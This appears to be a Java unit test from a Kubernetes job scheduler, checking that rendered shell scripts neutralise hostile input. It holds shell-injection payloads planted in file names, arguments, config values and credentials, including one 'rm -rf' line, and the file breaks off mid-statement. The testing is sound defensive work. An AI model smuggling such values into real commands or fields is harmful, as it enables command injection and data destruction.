package graal.systems.system.scheduler.k8s;

/*-
 * #%L
 * Graal Platform
 * %%
 * Copyright (C) 2024 GraalSystems
 * SPDX-License-Identifier: Apache-2.0
 * #L%
 */

import freemarker.template.TemplateModelException;
import graal.systems.common.FreemarkerRenderer;
import graal.systems.common.freemarker.ShellQuoteTemplateModel;
import graal.systems.system.AirflowOptions;
import graal.systems.system.BashOptions;
import graal.systems.system.BeamOptions;
import graal.systems.system.DatabaseMigrationOptions;
import graal.systems.system.DbtOptions;
import graal.systems.system.FileLibrary;
import graal.systems.system.FlinkOptions;
import graal.systems.system.Job;
import graal.systems.system.JobRun;
import graal.systems.system.KnimeOptions;
import graal.systems.system.MxnetOptions;
import graal.systems.system.Options;
import graal.systems.system.PythonOptions;
import graal.systems.system.PytorchOptions;
import graal.systems.system.RayOptions;
import graal.systems.system.ResolvedLibrary;
import graal.systems.system.SASOptions;
import graal.systems.system.SparkOptions;
import graal.systems.system.TensorflowOptions;
import graal.systems.system.XgboostOptions;
import graal.systems.system.DaskOptions;
import graal.systems.system.FlinkClusterSpec;
import graal.systems.system.HiveOptions;
import graal.systems.system.JvmOptions;
import graal.systems.system.PulsarJobOptions;
import graal.systems.system.SqoopOptions;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.MethodSource;
import org.yaml.snakeyaml.LoaderOptions;
import org.yaml.snakeyaml.Yaml;
import org.yaml.snakeyaml.constructor.SafeConstructor;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.Collections;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.TreeMap;
import java.util.concurrent.TimeUnit;
import java.util.function.Consumer;
import java.util.function.Function;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.stream.Stream;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.junit.jupiter.api.Assumptions.assumeTrue;

/**
 * SEC-5 « Injection shell » (registre des écarts, fermé le 2026-10-06) : aucune valeur de
 * l'utilisateur — paramètre de job ou de run, nom de fichier, module, classe, option, conf,
 * variable d'environnement, programme SAS, mode low-code — n'est interprétée par le shell des
 * scripts que l'ordonnanceur rend.
 *
 * <h2>La preuve : on EXÉCUTE le script rendu</h2>
 * <p>Chaque gabarit est rendu avec des charges hostiles ({@code $(…)}, accents graves, {@code ;},
 * apostrophes, guillemets, sauts de ligne, ligne {@code EOF}, retour chariot, U+2028…), relu
 * dans le YAML de sa ConfigMap (ou de son init-container) comme Kubernetes le lirait, puis
 * exécuté par {@code bash} dans un bac à sable :</p>
 * <ul>
 *   <li>{@code PATH} vide : aucune commande externe n'est lancée. {@code command_not_found_handle}
 *       ENREGISTRE chaque appel (nom et arguments, un par un, dans un fichier à part) au lieu de
 *       l'exécuter, et rend {@code graal-sortie} sur sa sortie ; les commandes
 *       à chemin absolu (spark-submit, flink, knime) sont des fonctions qui font de même ;</li>
 *   <li>chaque charge appelle {@code graal_pwned}, une fonction qui écrit un témoin : si une charge
 *       était interprétée — même dans un sous-shell —, le témoin existerait ;</li>
 *   <li>{@code /workspace} et {@code /tmp/} sont redirigés dans un dossier temporaire du test
 *       (aucune écriture hors de lui).</li>
 * </ul>
 * <p>On vérifie alors que le témoin n'existe pas, ET que chaque charge arrive intacte, en UN seul
 * argument, à la commande qui devait la recevoir (python3, spark-submit, git…) : une valeur
 * normale garde donc son comportement.</p>
 */
class ShellInjectionTemplatesTest {

    private static final Path BASH = Path.of("/bin/bash");

    /** Des charges qui appellent toutes {@code graal_pwned} si le shell les interprète. */
    static final List<String> PAYLOADS = List.of(
            "$(graal_pwned)",
            "`graal_pwned`",
            "; graal_pwned; #",
            "' ; graal_pwned ; '",
            "\" ; graal_pwned ; \"",
            "x\ngraal_pwned\nEOF\ngraal_pwned",
            "x\r\ngraal_pwned",
            "| graal_pwned",
            "&& graal_pwned",
            "${IFS}graal_pwned",
            "a'b\"c$d`e\\f",
            "x graal_pwned y",
            "; rm -rf ./sec5-victim #",
            "-- --help $(graal_pwned)");

    static final List<String> RUN_PARAMETERS = List.of("run-$(graal_pwned)", "run '\\'' $(graal_pwned)");
    static final String FILE = "main $(graal_pwned) 'x'.py";
    static final String MODULE = "pipeline.m$(graal_pwned)";
    /** L'environnement du pod rejoué (index d'un Job indexé, IP du pod), posé dans le modèle par un cas. */
    static final String SANDBOX_ENV = "sec5SandboxEnv";

    private final FreemarkerRenderer renderer = new FreemarkerRenderer(Optional.empty());

    // --- shq, seul ------------------------------------------------------------------------------

    @Test
    @DisplayName("shq : apostrophes en cas courant, $'…' dès qu'un caractère de contrôle apparaît, NUL refusé")
    void quoteIsSingleQuotedOrAnsiC() throws Exception {
        assertThat(ShellQuoteTemplateModel.quote("arg0")).isEqualTo("'arg0'");
        assertThat(ShellQuoteTemplateModel.quote("")).isEqualTo("''");
        assertThat(ShellQuoteTemplateModel.quote("it's")).isEqualTo("'it'\\''s'");
        assertThat(ShellQuoteTemplateModel.quote("$(id)`id`;|&")).isEqualTo("'$(id)`id`;|&'");
        assertThat(ShellQuoteTemplateModel.quote("a\nb'c\\d")).isEqualTo("$'a\\x0Ab\\'c\\\\d'");
        assertThat(ShellQuoteTemplateModel.quote("a b")).isEqualTo("$'a\\xE2\\x80\\xA8b'");
        for (String payload : PAYLOADS) {
            assertThat(ShellQuoteTemplateModel.quote(payload)).as(payload)
                    .doesNotContain("\n").doesNotContain("\r").doesNotContain(" ").doesNotContain(" ");
        }
        assertThatThrownBy(() -> ShellQuoteTemplateModel.quote("a\0b")).isInstanceOf(TemplateModelException.class);
    }

    @Test
    @DisplayName("shq : bash relit chaque charge octet pour octet, en un seul argument, sans rien exécuter")
    void bashReadsBackEveryPayloadVerbatim(@TempDir Path dir) throws Exception {
        assumeTrue(Files.isExecutable(BASH), "bash absent");
        StringBuilder script = new StringBuilder("graal_args");
        for (String payload : PAYLOADS) {
            script.append(' ').append(ShellQuoteTemplateModel.quote(payload));
        }
        Sandbox sandbox = Sandbox.run(dir, script.toString(), Map.of());
        sandbox.assertNothingInjected();
        assertThat(sandbox.records("GRAAL_ARGS")).containsExactlyElementsOf(PAYLOADS);
    }

    // --- les scripts run.sh, rendus puis exécutés ------------------------------------------------

    record Case(String name, String template, Function<Path, Map<String, Object>> model, Consumer<Sandbox> expectations) {
        @Override
        public String toString() {
            return name;
        }
    }

    static Stream<Case> runScripts() {
        List<String> parameters = new ArrayList<>(PAYLOADS);
        parameters.addAll(RUN_PARAMETERS);
        List<Case> cases = new ArrayList<>();

        cases.add(new Case("python (fichier)", "python.run.sh.yaml.ftl", dir -> {
            PythonOptions o = (PythonOptions) TemplateModels.options("python");
            o.setFile(FILE);
            return model(o);
        }, s -> s.assertCall("python3", List.of(), "/workspace/" + FILE, parameters)));

        cases.add(new Case("python (module)", "python.run.sh.yaml.ftl", dir -> {
            PythonOptions o = (PythonOptions) TemplateModels.options("python");
            o.setFile(null);
            o.setModule(MODULE);
            return model(o);
        }, s -> s.assertCall("python3", concat(List.of("-m", MODULE), parameters), null, List.of())));

        cases.add(new Case("bash", "bash.run.sh.yaml.ftl", dir -> {
            BashOptions o = (BashOptions) TemplateModels.options("bash");
            // `lines` EST le code du job : il passe ses arguments à graal_args, qui les enregistre.
            o.setLines(List.of("graal_args \"$@\""));
            return model(o);
        }, s -> assertThat(s.records("GRAAL_ARGS")).containsExactlyElementsOf(parameters)));

        cases.add(new Case("bash (heredoc dans la commande)", "bash.run.sh.yaml.ftl", dir -> {
            BashOptions o = (BashOptions) TemplateModels.options("bash");
            // Un heredoc ne se termine que sur son terminateur en COLONNE 0 : indentées par le gabarit, ces lignes ne
            // finissaient jamais (« here-document delimited by end-of-file », dev/smoke/mlflow-k3d.py, 2026-11-08).
            o.setLines(List.of("IFS= read -r -d '' TEXTE <<'FIN' || true", "  garde son indentation $(graal_pwned)", "FIN",
                    "graal_args \"${TEXTE%$'\\n'}\""));
            return model(o);
        }, s -> assertThat(s.records("GRAAL_ARGS")).containsExactly("  garde son indentation $(graal_pwned)")));

        cases.add(new Case("airflow", "airflow.run.sh.yaml.ftl", dir -> {
            AirflowOptions o = (AirflowOptions) TemplateModels.options("airflow");
            o.setDagId("dag $(graal_pwned) ; graal_pwned");
            return model(o);
        }, s -> {
            // Lot L05 : dag.test() dans le pod ; l'identifiant et les paramètres arrivent en arguments.
            s.assertCall("airflow", List.of("db", "migrate"), null, List.of());
            s.assertCall("python3", List.of(), "graal_airflow_test.py", concat(List.of("dag $(graal_pwned) ; graal_pwned"), parameters));
        }));

        cases.add(new Case("iceberg-migration", "iceberg-migration.run.sh.yaml.ftl", dir -> {
            Map<String, Object> root = jvmModel(TemplateModels.options("iceberg-migration"));
            // Un plan et une conf que la validation refuserait, posés DIRECTEMENT : le gabarit doit tenir seul.
            Map<String, Object> model = new java.util.LinkedHashMap<>();
            model.put("conf", Map.of("spark.hadoop.hive.metastore.uris", "thrift://h:9083$(graal_pwned)"));
            model.put("plan", "{\"action\":\"copy\",\"tables\":[\"a.b'$(graal_pwned)'\"]}");
            root.put(IcebergMigrationSources.MODEL, model);
            return root;
        }, s -> s.assertCall("/opt/spark/bin/spark-submit", List.of(), "/tmp/graal-iceberg-migration/iceberg_migration.py",
                List.of("{\"action\":\"copy\",\"tables\":[\"a.b'$(graal_pwned)'\"]}"))));

        cases.add(new Case("kafka-mirror", "kafka-mirror.run.sh.yaml.ftl", dir -> {
            Map<String, Object> root = jvmModel(TemplateModels.options("kafka-mirror"));
            try {
                Files.createDirectories(dir.resolve("tmp/graal-mirror"));
                Path secrets = dir.resolve("workspace/secrets/unseal.properties");
                Files.createDirectories(secrets.getParent());
                Files.writeString(secrets, "KAFKA_SRC_PASSWORD=p$(graal_pwned)`graal_pwned`\n", StandardCharsets.UTF_8);
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
            // Des lignes et un utilisateur que la validation refuserait, posés DIRECTEMENT : le gabarit doit tenir seul.
            Map<String, Object> model = new java.util.LinkedHashMap<>();
            model.put("lines", List.of("source.bootstrap.servers=k1:9092$(graal_pwned)", "x=`graal_pwned`"));
            model.put("sasl", List.of(Map.of("alias", "source", "mechanism", "SCRAM-SHA-512", "username", "u' ; graal_pwned ; '",
                    "passwordEnv", "KAFKA_SRC_PASSWORD")));
            model.put("destinations", List.of());
            model.put("durationSeconds", 120);
            root.put(KafkaMirrorSources.MODEL, model);
            return root;
        }, s -> {
            s.assertCall("timeout", List.of("120", "/opt/kafka/bin/connect-mirror-maker.sh"), "graal-mirror/mm2.properties", List.of());
            assertThat(s.file("tmp/graal-mirror/mm2.properties"))
                    .contains("source.bootstrap.servers=k1:9092$(graal_pwned)\nx=`graal_pwned`\n")
                    .contains("source.sasl.jaas.config=org.apache.kafka.common.security.scram.ScramLoginModule required"
                            + " username=\"u' ; graal_pwned ; '\" password=\"p$(graal_pwned)`graal_pwned`\";");
        }));

        cases.add(new Case("compare", "compare.run.sh.yaml.ftl", dir -> {
            Map<String, Object> root = jvmModel(TemplateModels.options("compare"));
            // Un plan et une conf que la validation refuserait, posés DIRECTEMENT : le gabarit doit tenir seul.
            Map<String, Object> model = new java.util.LinkedHashMap<>();
            model.put("conf", Map.of("spark.hadoop.hive.metastore.uris", "thrift://h:9083$(graal_pwned)"));
            model.put("plan", "{\"left\":{\"kind\":\"hive\",\"table\":\"a'$(graal_pwned)'\"}}");
            root.put(CompareSources.MODEL, model);
            return root;
        }, s -> s.assertCall("/opt/spark/bin/spark-submit", List.of(), "/tmp/graal-compare/compare.py",
                List.of("{\"left\":{\"kind\":\"hive\",\"table\":\"a'$(graal_pwned)'\"}}"))));

        cases.add(new Case("hdfs-copy", "hdfs-copy.run.sh.yaml.ftl", dir -> {
            Map<String, Object> root = jvmModel(TemplateModels.options("hdfs-copy"));
            // Des valeurs que la validation refuserait, posées DIRECTEMENT dans le modèle : le gabarit doit tenir seul.
            Map<String, Object> model = new java.util.LinkedHashMap<>();
            model.put("pairs", List.of(Map.of("source", "hdfs://nn:8020/a'$(graal_pwned)'", "destination", "s3a://lac/b`graal_pwned`")));
            model.put("overwrite", false);
            model.put("verify", true);
            model.put("maps", 3);
            model.put("user", "etl$(graal_pwned)");
            model.put("conf", Map.of());
            root.put(HdfsCopySources.MODEL, model);
            return root;
        }, s -> {
            s.assertCall("/opt/hadoop/bin/hadoop", List.of("distcp", "-Dmapreduce.framework.name=local", "-m", "3", "-update", "-skipcrccheck",
                    "hdfs://nn:8020/a'$(graal_pwned)'", "s3a://lac/b`graal_pwned`"), null, List.of());
            assertThat(s.stdout).contains("GRAAL_RUN_RESULTS {\"exit_code\":1");
        }));

        cases.add(new Case("hadoop-assess", "hadoop-assess.run.sh.yaml.ftl", dir -> {
            Map<String, Object> root = model(TemplateModels.options("hadoop-assess"));
            // La configuration est un document de graal-api, mais elle porte des chemins écrits par l'utilisateur.
            root.put(HadoopAssessSources.MODEL, "{\"hdfs_paths\":[\"/a'$(graal_pwned)'\",\"/b`graal_pwned`\"],\"sources\":{}}");
            return root;
        }, s -> {
            s.assertCall("python3", List.of("-m", "graal_hadoop_assess"), "/tmp/graal-hadoop-assess.json", List.of());
            // La configuration arrive à l'octet près : ni $(…) ni `…` n'ont été interprétés.
            assertThat(s.file("tmp/graal-hadoop-assess.json"))
                    .isEqualTo("{\"hdfs_paths\":[\"/a'$(graal_pwned)'\",\"/b`graal_pwned`\"],\"sources\":{}}");
        }));

        // ADR 0048 : entraînements distribués. Le pod rejoué est celui d'un WORKER qui exécute le module
        // (MXNet : index 2, les index 0 et 1 sont le scheduler et le serveur ps-lite).
        for (String type : List.of("mxnet", "pytorch", "tensorflow", "xgboost")) {
            cases.add(new Case(type, type + ".run.sh.yaml.ftl", dir -> {
                Options o = TemplateModels.options(type);
                switch (o) {
                    case MxnetOptions m -> m.setModule(MODULE);
                    case PytorchOptions p -> p.setModule(MODULE);
                    case TensorflowOptions t -> t.setModule(MODULE);
                    case XgboostOptions x -> x.setModule(MODULE);
                    default -> throw new IllegalStateException(type);
                }
                Map<String, Object> root = model(o);
                root.put(SANDBOX_ENV, Map.of("JOB_COMPLETION_INDEX", type.equals("mxnet") ? "2" : "1", "POD_IP", "10.42.0.7"));
                return root;
            }, s -> s.assertCall(type.equals("pytorch") ? "torchrun" : "python3", concat(List.of("-m", MODULE), parameters), null, List.of())));
        }

        cases.add(new Case("dask", "dask.run.sh.yaml.ftl", dir -> {
            DaskOptions o = (DaskOptions) TemplateModels.options("dask");
            o.setFile(FILE);
            o.setModuleName(MODULE);
            o.setFunctionName("f$(graal_pwned)");
            return model(o);
        }, s -> s.assertCall("python3", List.of(), "/tmp/graal_dask_run.py", parameters)));

        cases.add(new Case("ray", "ray.run.sh.yaml.ftl", dir -> {
            RayOptions o = (RayOptions) TemplateModels.options("ray");
            o.setModuleName(MODULE);
            return model(o);
        }, s -> s.assertCall("python3", concat(List.of("-m", MODULE), parameters), null, List.of())));

        cases.add(new Case("dbt", "dbt.run.sh.yaml.ftl", dir -> {
            DbtOptions o = (DbtOptions) TemplateModels.options("dbt");
            o.setCommand("run test");
            o.setProfile("/workspace/profiles");
            o.setTarget("dev $(graal_pwned)");
            write(dir.resolve("workspace/profiles/profiles.yml"), "graal: {}\n");
            return model(o);
        }, s -> {
            s.assertCall("dbt", concat(List.of("--no-use-colors", "run", "--project-dir"), List.of()), null, List.of());
            s.assertCall("dbt", List.of("--target", "dev $(graal_pwned)"), null, parameters);
            s.assertCall("dbt", List.of("test"), null, List.of());
        }));

        // ADR 0110 : dlt tiré de git. Le dépôt cloné par git-clone est simulé (/workspace/repo/.git) ; module, fichier,
        // répertoires et paramètres hostiles (DltPrograms les refuserait, shq les neutralise quand même).
        for (boolean module : List.of(true, false)) {
            cases.add(new Case(module ? "dlt (module)" : "dlt (fichier)", "dlt.run.sh.yaml.ftl", dir -> {
                graal.systems.system.DltOptions o = (graal.systems.system.DltOptions) TemplateModels.options("dlt-git");
                o.setModule(module ? MODULE : null);
                o.setFile(module ? null : FILE);
                o.setProjectDir("extract $(graal_pwned)");
                o.setPythonPath("src';graal_pwned;'");
                o.setPipelineName("p$(graal_pwned)");
                o.setParameters(List.of("--since", "$(graal_pwned)"));
                write(dir.resolve("workspace/repo/.git/HEAD"), "ref: refs/heads/main\n");
                Map<String, Object> root = model(o);
                // les paramètres hostiles du run sont posés APRÈS prepared() : le modèle dlt les relit, comme preDlt
                root.put(DltRunModel.MODEL, DltRunModel.model((Job) root.get("job"), (JobRun) root.get("run"), true,
                        "registry.example.com/graal-runtime/dlt:test"));
                return root;
            }, s -> {
                List<String> arguments = concat(List.of("--since", "$(graal_pwned)"), parameters);
                if (module) {
                    s.assertCall("python", concat(List.of("-m", MODULE), arguments), null, List.of());
                } else {
                    s.assertCall("python", List.of(FILE), null, arguments);
                }
                s.assertCall("python3", List.of("-I"), "graal-results.py", List.of());
                s.assertCall("python3", List.of("-I"), "graal-openlineage.py", List.of());
            }));
        }

        // project_dir (2026-10-21) : le projet est dans l'image du client, aucune bibliothèque.
        cases.add(new Case("dbt (projet dans l'image)", "dbt.run.sh.yaml.ftl", dir -> {
            DbtOptions o = (DbtOptions) TemplateModels.options("dbt");
            o.setCommand("build");
            o.setProjectDir("/workspace/image/app/transform");
            o.setProfile("profiles");
            o.setTarget("dev $(graal_pwned)");
            write(dir.resolve("workspace/image/app/transform/dbt_project.yml"), "name: c360\n");
            write(dir.resolve("workspace/image/app/transform/profiles/profiles.yml"), "graal: {}\n");
            return model(o);
        }, s -> {
            s.assertCall("dbt", List.of("--no-use-colors", "build", "--project-dir"), null, List.of());
            s.assertCall("dbt", List.of("--target", "dev $(graal_pwned)"), null, parameters);
        }));

        // ADR 0118 : dbt tiré de git. Le dépôt cloné est simulé ; dossiers et cible hostiles (DbtGit les refuserait).
        cases.add(new Case("dbt (git)", "dbt.run.sh.yaml.ftl", dir -> {
            DbtOptions o = (DbtOptions) TemplateModels.options("dbt-git");
            o.setProjectDir("transform $(graal_pwned)");
            o.setProfile("profils `graal_pwned`");
            o.setTarget("dev $(graal_pwned)");
            write(dir.resolve("workspace/repo/.git/HEAD"), "ref: refs/heads/main\n");
            write(dir.resolve("workspace/repo/transform $(graal_pwned)/dbt_project.yml"), "name: c360\n");
            write(dir.resolve("workspace/repo/profils `graal_pwned`/profiles.yml"), "graal: {}\n");
            return model(o);
        }, s -> {
            s.assertCall("dbt", List.of("--no-use-colors", "build", "--project-dir"), null, List.of());
            s.assertCall("dbt", List.of("--target", "dev $(graal_pwned)"), null, parameters);
        }));

        // ADR 0118 : dbmate tiré de git ; chemins hostiles posés dans le modèle (DbmatePrograms les refuserait).
        cases.add(new Case("dbmate (git)", "dbmate.run.sh.yaml.ftl", dir -> {
            graal.systems.system.DbmateOptions o = (graal.systems.system.DbmateOptions) TemplateModels.options("dbmate-git");
            o.setMigrationsDir("db $(graal_pwned)/migrations");
            o.setAfter("scripts/apply $(graal_pwned).py");
            o.setPythonPath("scripts`graal_pwned`");
            write(dir.resolve("workspace/repo/.git/HEAD"), "ref: refs/heads/main\n");
            write(dir.resolve("workspace/repo/db $(graal_pwned)/migrations/001.sql"), "-- migrate:up\n");
            Map<String, Object> root = model(o);
            root.put(SANDBOX_ENV, Map.of("DATABASE_URL", "postgresql://u@h/db"));
            return root;
        }, s -> {
            s.assertCall("dbmate", List.of("--env-file", "/dev/null", "--migrations-dir"), "db $(graal_pwned)/migrations",
                    List.of("--no-dump-schema", "up"));
            s.assertCall("python3", List.of("scripts/apply $(graal_pwned).py"), null, List.of());
        }));

        cases.add(new Case("spark", "spark.run.sh.yaml.ftl", dir -> {
            SparkOptions o = (SparkOptions) TemplateModels.options("spark");
            o.setMainClassName("fr.example.Main$(graal_pwned)");
            o.setConf(new TreeMap<>(Map.of("spark.graal.sonde", "v' ; graal_pwned ; '\n$(graal_pwned)",
                    "spark.kubernetes.$(graal_pwned)", "ignoree")));
            o.setLibraries(List.of("org.example:lib:1$(graal_pwned)"));
            Map<String, Object> root = model(o);
            root.put("main_file", resolved(FILE));
            root.put("py_files", List.of(resolved("dep $(graal_pwned).zip")));
            return root;
        }, s -> {
            s.assertCall("/opt/spark/bin/spark-submit", List.of("--class", "fr.example.Main$(graal_pwned)"), null, List.of());
            s.assertCall("/opt/spark/bin/spark-submit", List.of("--conf", "spark.graal.sonde=v' ; graal_pwned ; '\n$(graal_pwned)"), null, List.of());
            s.assertCall("/opt/spark/bin/spark-submit", List.of("--packages", "org.example:lib:1$(graal_pwned)"), null, List.of());
            s.assertCall("/opt/spark/bin/spark-submit", List.of(), "/workspace/" + FILE, parameters);
            s.assertCall("/opt/spark/bin/spark-submit", List.of("--py-files"), "/workspace/dep $(graal_pwned).zip", List.of());
            assertThat(s.stdout).contains("conf ignorée (sans objet dans un seul pod) : spark.kubernetes.$(graal_pwned)\n");
        }));

        // ADR 0105, lot H9 : le lignage OpenLineage. Les événements du fichier sont des DONNÉES (le run les écrit) :
        // réimprimés tels quels, 20 au plus, aucun exécuté ; une ligne de 2 Mio, un START, un COMPLETE sans jeu sont
        // écartés. Écouteur de l'utilisateur rendu en un seul --conf (image sans le jar : le sien seul) ; une clé
        // spark.openlineage.* de l'utilisateur est réservée à la plateforme.
        cases.add(new Case("spark (lignage, événements hostiles)", "spark.run.sh.yaml.ftl", dir -> {
            SparkOptions o = (SparkOptions) TemplateModels.options("spark");
            o.setConf(new TreeMap<>(Map.of("spark.extraListeners", " fr.example.L$(graal_pwned) ,",
                    "spark.openlineage.transport.type", "http")));
            Path events = dir.resolve("tmp/graal-lineage/events.jsonl");
            StringBuilder lines = new StringBuilder();
            lines.append("{\"eventType\":\"COMPLETE\",\"outputs\":[{\"name\":\"").append("x".repeat(2 * 1024 * 1024)).append("\"}]}\n");
            lines.append("{\"eventType\":\"START\",\"outputs\":[{\"name\":\"t\"}]}\n");
            lines.append("{\"eventType\":\"COMPLETE\",\"inputs\":[],\"outputs\":[]}\n");
            for (int i = 0; i < 50; i++) {
                lines.append("{\"eventType\":\"COMPLETE\",\"inputs\":[{\"name\":\"$(graal_pwned)`graal_pwned`").append(i)
                        .append("\"}],\"outputs\":[{\"name\":\"t'; graal_pwned; '\"}]}\n");
            }
            try {
                Files.createDirectories(events.getParent());
                Files.writeString(events, lines);
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
            Map<String, Object> root = model(o);
            root.put("main_file", resolved(FILE));
            return root;
        }, s -> {
            s.assertCall("/opt/spark/bin/spark-submit", List.of("--conf", "spark.extraListeners=fr.example.L$(graal_pwned)"), null, List.of());
            List<String> reprinted = s.stdout.lines().filter(l -> l.startsWith("GRAAL_OPENLINEAGE ")).toList();
            assertThat(reprinted).hasSize(20);
            assertThat(reprinted.getFirst()).isEqualTo("GRAAL_OPENLINEAGE {\"eventType\":\"COMPLETE\",\"inputs\":[{\"name\":"
                    + "\"$(graal_pwned)`graal_pwned`0\"}],\"outputs\":[{\"name\":\"t'; graal_pwned; '\"}]}");
            assertThat(s.stdout).contains("spark.openlineage.transport.type").contains("Lignage OpenLineage : 20 événement(s) réimprimé(s)");
        }));

        cases.add(new Case("flink", "flink.run.sh.yaml.ftl", dir -> {
            FlinkOptions o = (FlinkOptions) TemplateModels.options("flink");
            o.setMainClassName("fr.example.Pipeline$(graal_pwned)");
            o.setConf(new TreeMap<>(Map.of(
                    "pipeline.name", "2\" ; graal_pwned ; \"\n$(graal_pwned)",
                    "kubernetes.$(graal_pwned)", "x")));
            Map<String, Object> root = model(o);
            root.put("main_file", resolved(FILE));
            root.put("libraries", List.of(resolved("dep $(graal_pwned).jar")));
            root.put("localRuntime", LocalRuntimeMode.model(o, TemplateModels.instanceTypes()));
            return root;
        }, s -> {
            s.assertCall("/opt/flink/bin/flink", List.of("-Dpipeline.name=2\" ; graal_pwned ; \"\n$(graal_pwned)"), null, List.of());
            s.assertCall("/opt/flink/bin/flink", List.of("-C"), "/workspace/dep $(graal_pwned).jar", List.of());
            s.assertCall("/opt/flink/bin/flink", List.of("-c", "fr.example.Pipeline$(graal_pwned)"), "/workspace/" + FILE, parameters);
            assertThat(s.stdout).contains("conf ignoree (sans objet dans un seul pod) : kubernetes.$(graal_pwned)\n");
        }));

        // Lot L04 (2026-10-10) : les types JVM, flux et Hadoop. Classe, propriétés, chemins, sujets, ligne
        // Sqoop, HiveQL : chacun arrive intact, en UN argument, à la commande qui devait le recevoir.
        Map<String, String> hostileProperties = new TreeMap<>(Map.of(
                "graal.sonde", "v' ; graal_pwned ; '\n$(graal_pwned)",
                "cle $(graal_pwned)", "`graal_pwned`"));
        for (String type : List.of("spring-batch", "spring-cloud-data-flow", "akka-data-pipeline")) {
            cases.add(new Case(type, "jvm.run.sh.yaml.ftl", dir -> {
                JvmOptions o = (JvmOptions) TemplateModels.options(type);
                o.setMainClassName("fr.example.Main$(graal_pwned)");
                o.setProperties(hostileProperties);
                Map<String, Object> root = jvmModel(o);
                return root;
            }, s -> {
                s.assertCall("java", List.of(), "-Dgraal.sonde=v' ; graal_pwned ; '\n$(graal_pwned)", List.of());
                s.assertCall("java", List.of(), "-Dcle $(graal_pwned)=`graal_pwned`", List.of());
                s.assertCall("java", List.of(), "fr.example.Main$(graal_pwned)", parameters);
                s.assertCall("java", List.of(), "/workspace/app/dep $(graal_pwned).jar", List.of());
            }));
        }
        cases.add(new Case("beam (DirectRunner)", "jvm.run.sh.yaml.ftl", dir -> {
            JvmOptions o = (JvmOptions) TemplateModels.options("beam");
            o.setMainClassName("fr.example.Pipeline$(graal_pwned)");
            return jvmModel(o);
        }, s -> s.assertCall("java", List.of(), "fr.example.Pipeline$(graal_pwned)",
                concat(List.of("--runner=DirectRunner", "--targetParallelism=2"), parameters))));
        cases.add(new Case("beam (FlinkRunner, cluster du run)", "jvm.run.sh.yaml.ftl", dir -> {
            JvmOptions o = (JvmOptions) TemplateModels.options("beam-flink");
            o.setMainClassName("fr.example.Pipeline$(graal_pwned)");
            Map<String, Object> root = jvmModel(o);
            // Le cluster « répond » : sa vue d'ensemble est déjà là (curl est enregistré, pas lancé).
            writeOverview(dir, 2);
            return root;
        }, s -> s.assertCall("java", List.of(), "fr.example.Pipeline$(graal_pwned)",
                concat(List.of("--runner=FlinkRunner", "--flinkMaster=fjm-runkey:8081", "--parallelism=8"), parameters))));
        // §3.22 (2026-11-09) : Beam PYTHON. Fichier, module et paramètres hostiles arrivent intacts, en UN argument, à python3.
        cases.add(new Case("beam python (fichier, DirectRunner)", "beam-python.run.sh.yaml.ftl", dir -> {
            BeamOptions o = (BeamOptions) TemplateModels.options("beam-python");
            o.setFile(FILE);
            return model(o);
        }, s -> s.assertCall("python3", List.of(), "/workspace/" + FILE,
                concat(List.of("--runner=DirectRunner", "--direct_num_workers=2", "--direct_running_mode=multi_processing"), parameters))));
        cases.add(new Case("beam python (module, FlinkRunner, cluster du run)", "beam-python.run.sh.yaml.ftl", dir -> {
            BeamOptions o = (BeamOptions) TemplateModels.options("beam-python-flink");
            o.setFile(null);
            o.setModule(MODULE);
            Map<String, Object> root = model(o);
            writeOverview(dir, 2);
            // Le jar du serveur de jobs que l'image beam-python précharge (BEAM_FLINK_JOB_SERVER_JAR).
            Path jar = dir.resolve("job-server $(graal_pwned).jar");
            try {
                Files.writeString(jar, "jar", StandardCharsets.UTF_8);
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
            root.put(SANDBOX_ENV, Map.of("BEAM_FLINK_JOB_SERVER_JAR", jar.toString()));
            // 2026-11-10 : les paquets déposés partent aux TaskManagers. Noms hostiles ; une roue déposée deux fois
            // (/workspace et /workspace/files) et une roue « construite » du même nom ne partent qu'UNE fois.
            write(dir.resolve("workspace/dep $(graal_pwned).whl"), "roue");
            write(dir.resolve("workspace/files/dep $(graal_pwned).whl"), "roue");
            write(dir.resolve("workspace/files/outil'x'`graal_pwned`.whl"), "roue");
            write(dir.resolve("workspace/lib $(graal_pwned).tar.gz"), "sdist");
            write(dir.resolve("workspace/setup.py"), "from setuptools import setup\n");
            write(dir.resolve("workspace/requirements.txt"), "graal-absent==1\n");
            // pip3 est enregistré, pas lancé : les roues qu'il aurait construites sont posées d'avance.
            write(dir.resolve("tmp/graal-beam-wheels/construit $(graal_pwned).whl"), "roue");
            write(dir.resolve("tmp/graal-beam-wheels/dep $(graal_pwned).whl"), "roue");
            return root;
        }, s -> {
            String ws = s.dir.resolve("workspace").toString();
            String built = s.dir.resolve("tmp") + "/graal-beam-wheels";
            List<String> wheel = List.of("wheel", "-q", "--no-cache-dir", "--disable-pip-version-check", "--no-deps",
                    "--no-build-isolation", "--no-index", "-w", built);
            s.assertCall("pip3", wheel, null, List.of(ws + "/lib $(graal_pwned).tar.gz"));
            s.assertCall("pip3", wheel, null, List.of(ws));
            s.assertCall("pip3", List.of("install", "-q", "--no-cache-dir", "--disable-pip-version-check", "--no-index",
                    "--no-deps", "--upgrade", "--target", s.dir.resolve("tmp") + "/graal-pylib"), null,
                    List.of(built + "/construit $(graal_pwned).whl", built + "/dep $(graal_pwned).whl"));
            s.assertCall("python3", List.of("-m", MODULE), null, concat(List.of("--runner=FlinkRunner",
                    "--flink_master=fjm-runkey:8081", "--parallelism=8",
                    "--flink_job_server_jar=" + s.dir.resolve("job-server $(graal_pwned).jar"), "--flink_submit_uber_jar",
                    "--environment_type=PROCESS",
                    "--environment_config={\"command\":\"/opt/apache/beam/boot\",\"env\":{\"PIP_NO_INDEX\":\"1\",\"PIP_FIND_LINKS\":\""
